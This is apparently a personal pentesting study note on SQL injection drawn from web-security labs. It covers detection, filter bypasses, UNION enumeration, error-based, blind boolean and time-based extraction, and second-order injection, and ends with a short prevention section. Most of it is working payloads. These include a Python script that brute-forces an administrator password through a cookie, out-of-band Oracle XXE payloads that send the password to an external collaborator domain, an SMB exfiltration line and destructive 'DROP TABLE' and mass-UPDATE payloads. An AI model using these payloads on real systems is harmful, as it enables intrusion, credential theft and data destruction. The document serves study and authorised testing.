An SQL-language-based vulnerability, which allows you to inject **SQL codes** to the database, and get unauthorized access into potentially sensitive data. 
That's why it's called "**S**tructured **Q**uery **L**anguage **i**njection".

You can detect SQLI manually, or using the burp suite's vulnerability scanner. Some hands-on techniques, if you see something that can communicate with the database, are: 
- trying the `'`, `"` symbols (and also with comments: `'--`, and to close it `''`)
- try to log in with a username (`username'--`)
- `' OR 1=1` and `' OR 1=2` 
-  check for blind SQLi by statements (`' AND '1'='1`, `' AND '1'='2`)
- trying with UNION commands (`' UNION SELECT NULL`)
- check for **blind error-based** SQLi (`' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a`, `AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a`)
- look after time delays, for **blind time-delay** SQLI (`'; IF (1=2) WAITFOR DELAY '0:0:10'--`,`'; IF (1=1) WAITFOR DELAY '0:0:10'--`)
- check for blind SQLi using OAST techniques, with different database syntaxes (an example for Oracle: `'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--`)


Here are the SQLi types as a tree:
![[62a7685ca6e7ce005d3f3afe-1716989638556.svg]]


You can find a cheat sheet here:
https://portswigger.net/web-security/sql-injection/cheat-sheet 

# Their Appearance (What to Test)

Most SQLI vulnerabilities occur within the `WHERE` clause of a `SELECT` query. (You'll get comfortable with it). or more specific

- in `UPDATE` statements, within the updated values/`WHERE` clause
- in `INSERT` statements, within the inserted values
- in `SELECT` statements, within the table- or column name
- in `SELECT` statements, within the `ORDER BY` clause


For instance, in a **URL**:
```HTTP
GET /auth?userId=2 HTTP/1.1
```

Would might run the query 

```SQL
SELECT user FROM users WHERE userId=2;
```



Or, in **headers**, such as "User-Agent", "X-Forwarded-For", "cookie", and basically anything, that can be stored inside of a database! You can easily check them, in ways such as 
![[Pasted image 20250221121206.png]]



But SQLi can occur in **any user-controllable** input that is processed by the application. For instance, it can be even in JSON or XML format. This can even help you, to obfuscate attacks that are otherwise blocked by a WAF. 

Or another WAF bypass methods, are encoding, case-modifications, etc (check below)! 


# What to Do First

Let's say you've just discovered an sqli vulnerability, a time delay, an error based or whatever. 
Before starting manual testing, and you would go for it like a little cow to her mother's teat, it is recommended first, to:

Save it as a file, with normal inputs, and try with **sqlmap!!!**

this can save you a looot of time

you probably want to try out other tools, such as **SQLNinja**, **JSQLi** (library) or **BBQSQL**!


## Here is how:

1. First, save it as an item, with your default inputs
![[Pasted image 20250201134855.png]]

Then, you can simply run sqlmap to it, with the command



```SQLMAP
sqlmap -r downloaded.file --dbs --dump
``` 

Good Luck!

# Bypass Techniques

## Login Bypass and Base Methodology

lets say a website has a function to a product category, to give you a gift. It would make the following request to the database: `SELECT * FROM products WHERE category = 'Gifts' AND released = 1`

We can also try to add `--` to the URL (comment indicator in SQL, this means the rest of the query is interpreted as a comment == removes it from the query)
`https://insecure-website.com/products?category=Gifts'--` 
result in SQL query would be 
`SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1` 
basically, we're avoiding the released flag, which allows you to display unreleased products. 


`https://insecure-website.com/products?category=Gifts'+OR+1=1--`



`SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1` this links all item in gifts, or 1 is equal to 1. As **1=1 is always true**, the query returns all items. But be careful, if it reaches an update or delete statement, and will be true, we can accidently make data loss. 
![[Pasted image 20240806175111.png]]






we can also try **administrator'--**. When the site checks for credentials to validate them (at a **login page**), and decide if these are right, it would look something like this: 
`SELECT * FROM users WHERE username = 'administrator'--' AND password = 'anything:p'`


If you're trying with administrator, and put the two `-` symbol after it, the password check will be "commented" loooool 
![[Pasted image 20240806182021.png]]



## Filter Bypass Via XML Encoding (HTML)

If special keywords are in a **blacklist**, you may should try trying with the following expressions:
- `OR` can be `||`
- `AND` can be `&&`
- let's say the `SELECT` keyword is on a blacklist. While blacklist elements are **case sensitive**, you can try to use with different variations first. For instance, `SElect` or `seLeCt`



As trying with a simple SQLi attack using Intruder, we can observe a critical message:
![[Pasted image 20241025171719.png]]

It means the server is using some kind of validation, AKA blacklist/WAF
The server sends it via XML, so we can try to **HTML encode** it's value that we suspect triggered the algorithm.

![[Pasted image 20241025171951.png]]

Which gives us back the unit numbers and the `null` value (which we selected)
![[Pasted image 20241025172042.png]]

Another way to encode our values is **XML entities**! (see https://portswigger.net/web-security/xxe/xml-entities)

For this, an extension called `Hackvertor` can be pretty useful! Encode it via **dec_entities/hax_entities**!
![[Pasted image 20241025172936.png]]
![[Pasted image 20241025172042.png]]
This also encodes our value, and it's more comfy. 


From the lab description, we know that the site has a table, called _users_ and columns, called _username_ and _password_! 
Lets try a request that selects every username and password paired using one SQL PoC:

`1 UNION SELECT username || ':' || password FROM users`
(We also set a `:` separator between the pairs, but if that gives a syntax error, try with `~`)

Which gave back when encoded
![[Pasted image 20241025173251.png]]


## Filter Bypass Via CHAR() Function

It's not strictly a form of encoding, but in some cases, it can be use to obfuscate your payload using the `CHAR()` function. 

This accepts a single decimal or hex code, and returns the matching character. Hex codes **must be prefixed with `0x`**

E.g both `CHAR(83)` and `CHAR(0x53)` will return the letter `S`!

Consider the `SELECT` function, if that is blacklisted, you can try 
`CHAR(83)+CHAR(69)+CHAR(76)+CHAR(69)+CHAR(67)+CHAR(84)`

It's processed when sent to the SQL, and will dynamically construct the `SELECT` keyword!

## No-Quote SQLi

No-Quote SQLi techniques are used, when the application filters/double quotes or escapes, These are mainly:

- Using **Numerical Values**: so use the data type that doesn't require quotes, e.g if `' OR '1'='1` is filtered, you can try `OR 1=1`, in a context where quotes aren't necessary
- Using **Comments**: to terminate the rest of the query, which might triggers the filter. For instance, if the input `admin'--` is blocked, you can try `admin--` 
- Using the **CONCAT()**: using this encoding technique, you can avoid using special characters. E.g `CONCAT(0x61, 0x64, 0x6d, 0x69, 0x6e)` constructs the string "admin"

## No Spaces ALlowed

When a query refuses to rely on spaces, and URL encoding won't work, you can try the following techniques:

- Use **Comments** instead of spaces: SQL comments can be used as `/**/`. It's pretty simple, you can just replace every space in the query with this symbols( `SELECT/**//*FROM/**/users/**/WHERE/**/name/**/='admin'` )
- Use **Tab** or **Newline Characters**: you can do that by the strings `\t` (tab) and `\n` (newline). This would look in practice, like `SELECT\t*\tFROM\tusers\tWHERE\tname\t=\t'admin'`
- Use **Alternative Characters**: or URL-encoded characters with different whitespace representations: `%09` (horizontal tab), `%0A` (line feed), `%0C` (form feed), `%0D` (carriage return), and `%A0` (non-breaking space). Simply replace spaces with them, and inspect which can work



# SQLi Types and Exploitation

## In-band SQLi


### UNION-based SQLi and Enumeration!!!

In case of an SQLi vulnerable application, where the application response contains the results of the query,    can allow the `UNION` keyword to retrieve data from **other** tables as well. This is called **_SQL injection UNION attack_**!

The `UNION` keyword allows you to use one or more `SELECT` queries. for example:
`SELECT a, b FROM table1 UNION SELECT c, d FROM table2`



#### Checking How Many Columns Required

When you perform an SQLi UNION attack, there are **two** methods to check, how many columns are being returned from the query 

- The first, is to inject a series of `ORDER BY` clauses, and increase the column index, until an error occurs. If the query starts with the `WHERE` clause, you could submit the following list:
```List
' ORDER BY 1-- 
' ORDER BY 2-- 
' ORDER BY 3-- 
etc.
```
**NOTE:** that you have to set a space after the two `--`, else the rest of the query will run to an error! Else, you need to use the `#` symbol. This alternative can't be used in some databases (e.g. in oracle).

The _ORDER BY_ sets an **order** to the column we are refering to (with it's number: 1, 2 and 3), so when there are no column the site can set an order to, means there is no such column on that number. E.g if the site has only 3 column, it can't refer to the 4th one, because it does not exists.


In case of an **Oracle Database**, the syntax would be the following:
```List
' UNION SELECT NULL FROM DUAL-- 
' UNION SELECT NULL, NULL FROM DUAL-- 
' UNION SELECT NULL, NULL, NULL FROM DUAL-- 
etc.
```
On oracle, every `SELECT` query **must use** the `FROM` keyword to specify a valid table. Instead of the table's name, we can use `DUAL` for this purpose!


**Conclusion**: check the orders until you run into an error!




- The second is via the `NULL` clause. The usage is:
```LIST
' UNION select NULL-- 
' UNION select NULL, NULL-- 
' UNION select NULL, NULL, NULL-- 
etc.
```
Here, NULL refers to the column name. If the number of nulls does not match the number of columns, the database returns an error.


**Conclusion**: add nulls, until the site responds with HTTP 200


#### Checking Which Column Contains String Data

After you determined the number of columns, you need to find out, which of them contains **string data**!

You can do it by:

```LIST
' UNION SELECT 'a',NULL,NULL-- 
' UNION SELECT NULL,'a',NULL-- 
' UNION SELECT NULL,NULL,'a'-- 
etc.
```

If it can't hold string types, the site responds with an error: means the data type is probably **int**!


In this example, the 2nd column has string data in it. 
![[Pasted image 20241205125718.png]]


#### Enumerating tables using information_schema


First, make sure we can get back actual data with our query. To do it, you could list the information_schema table, using the following PoC:
`' UNION SELECT table_name, NULL FROM information_schema.tables--`


**Then** if it worked, you can look up on table names you're interested in, by using the **WHERE** variable:
![[Pasted image 20250404130144.png]]
`' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_yknsnp'--`




Which gave back
![[Pasted image 20250404132032.png]]

Now that we know the password and the username's column names, we can get it's content by:
`' UNION SELECT username_wkaxjd, password_zrxgha FROM users_yknsnp--`



#### Retrieve Data Within a Single Column

Sometimes, the query can only return a single column. In this case, you should inculde a separator, or **string concatenation**

Here is an example for **Oracle**:

``' UNION SELECT NULL,NULL,username || '~' || password FROM users--``

`||` is a string concatenation on Oracle

Here are the other's syntax from the link above:

![[Pasted image 20241205144857.png]]





#### Examining The Database

##### Querying The Database Type and Version

Here are a few examples:

**Microsoft, MySQL**: `SELECT @@version`
**Oracle**: `SELECT * FROM v$version`
**PostgreSQL**: `SELECT version()`

An example PoC is:

`' UNION SELECT NULL, NULL @@version#`


**NOTE** that if you won't get back the response, you may have to change the comment as well, from `--` to `#`


##### Getting Table and Column Names

To list **tables**:


``SELECT * FROM information_schema.tables``


A full PoC would be:


`' UNION SELECT table_name, NULL FROM information_schema.tables--`



- You might need to search for useful names. 
![[Pasted image 20241205232341.png]]
Let's suggest that you find a Table called _Users_.



--
To list the **columns** of the table "_Users_" we found:


`SELECT * FROM information_schema.columns WHERE table_name = 'Users'`



or as a full PoC:


`' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='Users'--`
_This shows us the column names of the table "**Users**"_




--
To  check the **contents of the columns**:


`' UNION SELECT NULL, username ||'~'|| password FROM Users-`














### Error-based SQLi

You get an error if the SQLi payload were causing an error (even if just as an "internal error" message). There are 2 types you can possibly trigger:

- You can return a specific **divide-by-zero error!** 
- Or return error messages that outputs the data returned by the query. 

#### Error Messages


##### How To Spot Them

Let's say you injected a `'` to the `id` parameter, and it responds (**to errors**) as the following:

``` SQL Response
Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '''. Expected char`
```
By this, we can get knowledge of what is the full query, which makes easier to construct a successful attack!


##### Retrieving Data


The site only gives back error messages, and otherwise, we are **unable to retrieve data** that is visible, so it's still a blind SQLi!

To get responses with an error, you can trigger errors by using the **CHAR** function (which allows you to convert data type)
An example to test it, is:


`' AND CAST((SELECT 1) AS int)--`

In our case, the site responds with the message: "_Condition must be a boolean expression._". In this case, simply modify it as it wants:


`' AND 1=CAST((SELECT 1) AS int)--`

This looks fine. Let's check if we can receive data with that SELECT query:



`' AND 1=CAST((SELECT username FROM users) AS int)--`


In our case, the site responds with the message: "_Unterminated string literal started at position 95 in SQL_"

And the end of my query was **truncated!**
Well, before you'd get scared, it basically means it doesn't have enough characters to process the request (probably a rule sets how many characters are allowed) 
In this case, you can try to **delete the original value**, to free up additional characters, and use the `LIMIT` function and set it to 1!


![[Pasted image 20241217233551.png]]
Which will give back: "administrator: is not an integer". Meaning the first data in that table contains to the administrator, so we can simply do the same with the **password** column:


`' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`



#### Conditional Error-based 
##### Verifying If It's Vulnerable 

What if there is no use of the boolean technique? You could try to get a **divide-by-zero** error! 
IF the statement is true, then it will cause an error **(1/0)**, else it will just bring back the rows. 
Here are 2 examples:


_If it won't be successful, skip to the next technique (Blind Time-delay SQLi),_


`xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a` (should give back rows)
`xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a` (should give back error)

OR to Oracle:

`xyz' AND (SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual) = 'a`
`xyz' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual) = 'a`


- With the first input, the `CASE` expression evaluates to `'a'`, which does not cause any error.
- With the second input, it evaluates to `1/0`, which causes a divide-by-zero error.

##### Retrieving Data

To determine if a value exists in a table (**username exists**), you could use

1. 
`xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
- If the error occurs, means that there is an existing user on the name given



2. 
To determine the **character length** of a row (a password e.g), you could use


`xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
- If the request gives an error, our statement was true, so the length of the password **is greater** than one.    


- First, check if you try with setting the length **equal to** 1, the site should response 200 **without** an error code (meaning the statement is false, because the character **is not** equal to 1, but greater)
- Then automatize this
![[Pasted image 20241217212942.png]]

The site should response with an error code to the number of the character's length
![[Pasted image 20241217213103.png]]
This means our password is 20 characters long!


3. 
To determine the characters of the password, you could use:


`'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
- This checks if the first character of the password is whether 'a' or not!

To automatize this, first check if the PoC works:
![[Pasted image 20241217213459.png]]
Which if guesses the password, would give back:


![[Pasted image 20241217213558.png]]
This means our first character is `v`. 

4. 
Continue the attack with a **Cluster Bomb Attack!**
![[Pasted image 20241217215806.png]]


We can then basically see the password:
![[Pasted image 20241217215840.png]]
Watch out to short the results by error codes!






## Inferential (Blind) SQLi

Or "Inferential" SQLi is, when you can't see directly if the site responds to the injected query or not, and you have to use techniques to spot them, like time delay, or OAST techniques!
### Boolean-based SQLi

In case we can't see the results of the SQL query we sent (we can't decide it from the response code), we're talking about a blind SQLi!

In this case, UNION attacks are **not** effective! (it can't give back any rows, so neither will give rows from other tables)


### Checking the Database Type

Let's say you've found an SQLi vulnerability. To check if it's interpreting the query as a valid SQL syntax, check with the:

`'||(SELECT '')||'`
AND
`'||(SELECT '')||`

If it returns an error, check if the database is **oracle:**

`'||(SELECT '' FROM dual)||'`
AND
`'||(SELECT '' FROM dual)||`

As a PoC, if the site only responds to true or false statements, you could use:


`'AND 1=CONVERT(int, (SELECT @@version))`

(Note: not every db uses the syntax above. For further info, check out the link at the top!)


### Checking if The Site Is Vulnerable


Let's say we have a cookie we think can be vulnerable:
`Cookie: TrackingId=u5YD3PapBcR4lN3e7Tj4`

This cookie looks up at the database to select the user which has the trackingid given. But the response don't affect us, so it won't be displayed for us. Here takes Blind SQLi place!

The request SQL query would be:

`SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'`


In this case, you'd first rely on the **boolean technique**:
If the SQL query ran successfully, you'd get a message "welcome back!" 
You could use payloads to decide, if the site is vulnerable, which are:


`Cookie:...Tj4' AND '1'='1` (which is ture)

and

`Cookie:...Tj4' AND '1'='2` (which is false)





### Enumerating Tables And Columns

If we can't enumerate, we want to make sure that we try to output an **existing value.** For this, we want to check if there is an existing string value `x` from the users **table.** So this is how we'd enumerate tables!


`Cookie:...Tj4' AND (SELECT 'x' from users LIMIT 1)='x'--`


- with this query, we make sure that the 'x' value is selectable from the `users` table (x can be anything ofc, represents string data). If the statement is true, the table exists!

|                                                                                |
| ------------------------------------------------------------------------------ |
| `1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)` |
| SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret')))    |



To select **data from the table we found**, we could use nearly the same:


`Cookie:...Tj4' AND (SELECT username FROM users WHERE username='administrator')='administrator'--`

- If this becomes true as well, we made sure there IS an existing user under the name we given, in our case: `administrator`!





### Checking the Character's Length

Before beginning to brute-force the password, it is a better idea to check the password's length. To do this, you need to try the following query


`Cookie:...Tj4' AND (SELECT username FROM users WHERE username='administrator' AND LENGTH(password) =1)='administrator'--`

- This query checks if the password's length is equal to one. Of course, this will be false, so we have to try it with bigger numbers, and don't stop until we get the "Welcome back!" message.




To **automatize** this, simply send it to the intruder, and make an equal statement to the character number lenght:
![[Pasted image 20241213153555.png]]



Then filter the output to only give back the response that contains the `Welcome back!` message:
![[Pasted image 20241213153731.png]]



This will show only one, which has the character length statement true, meaning the brute-forced number is the number of the password length (20 in this case):
![[Pasted image 20241213153916.png]]


### Retrieving Data

To retrieve data through blind SQLi, you need to understand, how it works!
If boolean technique works, that means we can guess e.g contents of columns by checking **if our statement is true**. If it is, the site responds with the message "Welcome back!", meaning the guess of us is right:


`Cookie:...Tj4' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'--`


- This query sets a statement, that if the password's first character from the users table is in the password column is in the same place as 'administrator' (because we want the admin's pass), AND equal to 'a' becomes **true**, that means our first character is `a`!

Of course, we want to brute-force all of the characters, so in burp, you can do it with a **cluster bomb attack**, or with a simple python script!

#### Password Brute Force Using Burp

5. First, make sure that the PoC is working, by only guessing the first character:
![[Pasted image 20241206150432.png]]


6. Then filter the results to the ones that contain the text "Welcome" (in this scenario)
![[Pasted image 20241206150541.png]]
You found out the first character, which is `v`!


7. Go back, and select **Cluster Bomb Attack**, and set the first payload
![[Pasted image 20241206150716.png]]


8. Then select the character as the 2nd payload, and run the attack
![[Pasted image 20241206151335.png]]


9. After this, we should see only valid matches to the number of characters we found out the password is!
![[Pasted image 20241206151006.png]]


#### Password Brute-Force Using Python


Save it as a script, and don't forget to **modify the cookie values!** 


```python
import sys
import requests
import urllib3
import urllib

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def sqli_password(url):
    password_extracted = ""
    for i in range(1,21):
        for j in range(32,126):
            sqli_payload = "' and (select ascii(substring(password,%s,1)) from users where username='administrator')='%s'--" % (i,j)
            sqli_payload_encoded = urllib.parse.quote(sqli_payload)
            cookies = {'TrackingId': 'DGycEmCpwOEEOyYR' + sqli_payload_encoded, 'session': 'dZ7cGm4zAcivMnqzQDm8jWuIS3XLTsmU'} # Modify these!
            r = requests.get(url, cookies=cookies, verify=False, proxies=proxies)
            if "Welcome" not in r.text:
                sys.stdout.write('\r' + password_extracted + chr(j))
                sys.stdout.flush()
            else:
                password_extracted += chr(j)
                sys.stdout.write('\r' + password_extracted)
                sys.stdout.flush()
                break

def main():
    if len(sys.argv) != 2:
        print("(+) Usage: %s <url>" % sys.argv[0])
        print("(+) Example: %s www.example.com" % sys.argv[0])

    url = sys.argv[1]
    print("(+) Retrieving administrator password:")
    sqli_password(url)

if __name__ == "__main__":
    main()

```
























### Time-based SQLi


#### How to spot them

Let's say that the application catches errors, and handles them gracefully. In this case, the responds will be the same, regardless if the query has modified or not. 
If this happens, conditional errors **will not work!**



In this case, you could try the **boolean technique**, but by triggering time delays. 
As SQL queries are running in specific time-frames, you'll might be able to spot out, if the correct query's time is bigger or not.


To check **if it's vulnerable**, run:


`'; IF (1=2) WAITFOR DELAY '0:0:10'--`
AND
`'; IF (1=1) WAITFOR DELAY '0:0:10'--`


- **NOTE:** If your attempts are not successfully, try with other DB's syntax by **Looking Up the cheat sheet!**
https://portswigger.net/web-security/sql-injection/cheat-sheet 



- Don't forget to **URL encode them!** (the `;` symbol can't be processed without encoding, in some situations)
- Also note that this is the time delay for **Microsoft Database**, yours might not be the same (look up the cheat sheet at the top)

#### Enumeration

If the site responds with a different length of time, you'll be able to use it, using the **boolean technique**.

In a syntax for **PostgreSQLI**, you could **determine if a data exists**, with the following PoC:


`';SELECT CASE WHEN (username='administrator') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--`


- If the site sleeps, meaning our condition is true, so the username `administrator` does exist!

#### Retrieving Data 

To **check for a password length**, you first check if your syntax and statement is correct, and the site delays if the condition **is true**: 

10. 
`';SELECT CASE WHEN (username='administrator' AND LENGTH(password)>1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--`

11. 
Then, if the site delays, you can **change the symbol from > to =** and start  to **brute force**:
![[Pasted image 20241219000854.png]]


And look after higher values of **Response Completed** fields (the greatest time has the delay)
![[Pasted image 20241219001055.png]]



12. 
And for last but not least, brute-force each characters, using the following PoC:

`';SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--`


If you're using burp, you might won't be able to see the results by the payload's order. In this case, highlighting can be a solution, then filter the input to only give back the highlighted items, which then you can choose by order. Here is how it would look like:

![[Pasted image 20250107030909.png]]
(I highlighted every request that has it's response time 10.000 above. If the site works slowly, increase the sleep time!)


If it doesn't work, look at above: `Blind SQLi and Enumeration!!!` -->  `Boolian-based Blind SQLi`--> `Retrieving Data`



You also need to make sure to **monitor** the time taken for responses, for the results to be as reliable as possible: 
![[Pasted image 20241219002655.png]]




## OOB Blind SQLi


There is a case, when the application **asynchronously** carries out the query, and uses two threads (_one processes the original thread, another executes the SQL query_). 
In this case, the application's response doesn't depend on the query, meaning we **can't see difference in the applications behavior**.

In this case, we can trigger an **Out-of-band** interaction using our network. 

The most effective network protocol can be the **Domain Name System (DNS)**, because many networks allow free egress of DNS queries (because they're essential for normal operations, such as for production systems).


Also note. that it can be the most stealthy method, so with that, an attacker can minimise the risk of detection, and potentially avoid security alert mechanisms.

### How to Spot Them

If we can't determine even the database type, it can be a good idea to try with every syntax. You can find the **SQLi sheet** at the top!


In case you don't find it, you can still use **UNION SELECT**!

Here is an encoded example PoC for an **Oracle DB**:`'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--`

`'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(UNION+SELECT+password+where+username%3d'administrator'+FROM+users)||'.0efidv5ydywk3ltk4u7hodzwvn1ep5gt5.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--`

### Enumeration

Still use the cheat sheet!

Here is an encoded example PoC for an **Oracle DB**, that reads out the password for the _administrator_ user through an XXE:
`'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+where+username%3d'administrator')||'.j2m11eth1hk3r4h3sdv0cwnfj6pxdo5cu.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--`




The results will be shown like:
![[Pasted image 20250115015511.png]]

### Using SMB

Things can seem to be complicated, if DNS and HTTP queries are blocked. But in this case, we can also try with **SMB**!

Just setup your own server, and send the data there. An example PoC for a MySQL-DB can be:

`123'; SELECT @@version INTO OUTFILE '\\\\smb-ip\\smbdir\file.txt'; --`


## Second-order (Stored) SQLi

Or second-order SQLi occurs, when the user input is not being directly processed by the application, but being **stored** for future use.

This won't directly show the vulnerability, but later, when the application retrieves the data. 

### Base Logic 

This can sound a bit confusing, but it's not that hard. 
Hence it's true that it's challenging to identify, because it's basically not a "real-time" vulnerability

Let's say you're doing a **white-box** pentest, and you see this:

```php
if (isset($_POST['submit'])) {

    $ssn = $conn->real_escape_string($_POST['ssn']);

    $book_name = $conn->real_escape_string($_POST['book_name']);

    $author = $conn->real_escape_string($_POST['author']);

    $sql = "INSERT INTO books (ssn, book_name, author) VALUES ('$ssn', '$book_name', '$author')";

    if ($conn->query($sql) === TRUE) {

        echo "<p class='text-green-500'>New book added successfully</p>";

    } else {

        echo "<p class='text-red-500'>Error: " . $conn->error . "</p>";

    }

}
```


In this case, `real_escape_string` mitigates some risks, it **does not** secure the application against second order SQLi!!!


### Testing

Simply try to inject a value with the escape string, and see if it's processed. For the example above, try to inject `test'` as a value for the SSN:
![[Pasted image 20250203101505.png]]


You can also guess the query, if you're able to see the error:
![[Pasted image 20250205123722.png]]

This indicates that our request (m4t3y') caused a syntax error, meaning we are **able to modify the SQL query**!




E.g by setting this as the 'Book Name':


**DO NOT USE IT**, unless you're sure: 
`'; DROP TABLE books; --`




The site could runs on the following code here:
```php

if ( isset($_POST['update'])) { 
	$unique_id = $_POST['update']; 
	$ssn = $_POST['ssn_' . $unique_id]; 
	$new_book_name = $_POST['new_book_name_' . $unique_id];
	$new_author = $_POST['new_author_' . $unique_id]; 
	
	$update_sql = "UPDATE books SET book_name = '$new_book_name', author = '$new_author' WHERE ssn = '$ssn'; INSERT INTO logs (page) VALUES ('update.php');";
.. 
...
- ```

Meaning if we update the book's name to an SQL query, it might only runs, when the server is updating it's name in it's database (this can be any change, that's made by the user, and stored in a database. For instance, **changing our username**, or bio)

But it can't just be truncated to one value! By this, you can modify the whole database you can access! 


### Exploiting

When the update is done, and it's making the change in the database, this query runs:

```SQL
UPDATE books SET book_name = '$new_book_name', author = '$new_author' WHERE ssn = '123123';
```

Change the SSN's value to the following payload:


`12345'; UPDATE books SET book_name = 'Hacked'; --`

![[Pasted image 20250203103047.png]]

As this would be implemented as an SQL query, it would change every `book_name` to **hacked** :D



# Get Ready

From just having this note, you won't necessarily become good at exploiting SQLi, make sure to practice this specific topic:

https://portswigger.net/web-security/mystery-lab-challenge
![[Pasted image 20241218225103.png]]


# How to Prevent SQLi

You can prevent most instances by using **parameterized queries** instead of string concatenation within the query. 
These are also called "**prepared statements**"!


The following code is vulnerable to SQLi:

```SQL

String query = "SELECT * FROM products WHERE category = '"+ input + "'"; 
Statement statement = connection.createStatement(); 
ResultSet resultSet = statement.executeQuery(query);
```


And here is an example for a prepared statement:

``` SQL

PreparedStatement statement = connection.prepareStatement("SELECT * FROM products WHERE category = ?"); 
statement.setString(1, input); ResultSet resultSet = statement.executeQuery();
```


For detailed information, visit:
https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html

